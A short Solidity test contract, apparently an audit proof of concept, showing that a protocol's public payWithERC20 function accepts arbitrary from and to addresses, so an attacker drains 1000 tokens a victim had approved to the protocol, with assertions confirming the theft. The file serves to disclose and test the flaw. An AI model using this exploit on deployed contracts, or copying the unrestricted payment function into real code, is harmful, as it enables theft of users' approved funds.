// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_432_L05b2b3_r4 is ExhibitHarness {
    address constant USER1 = address(0xB0B1);
    address constant ATTACKER = address(0xA77AC4);
    address constant FEE = address(0xFEE);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _victim(USER1);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        // Normal owner configuration: enable the standard payment token and cost.
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setFeeCollectionWalletAddress(FEE);

        // Normal victim setup: mint tokens and approve the protocol so it can
        // charge fees during ordinary agent creation.
        mockToken.mint(USER1, 1000e18);
        vm.prank(USER1);
        mockToken.approve(address(blueprint), 1000e18);

        uint256 attackerBefore = mockToken.balanceOf(ATTACKER);
        uint256 victimBefore = mockToken.balanceOf(USER1);

        // Attack: payWithERC20 is public and takes arbitrary from/to addresses.
        // The spender is the protocol itself, which the victim already approved.
        vm.prank(ATTACKER);
        blueprint.payWithERC20(address(mockToken), 1000e18, USER1, ATTACKER);

        assertEq(mockToken.balanceOf(ATTACKER), attackerBefore + 1000e18, "attacker did not drain");
        assertEq(mockToken.balanceOf(USER1), victimBefore - 1000e18, "victim not drained");
    }
}
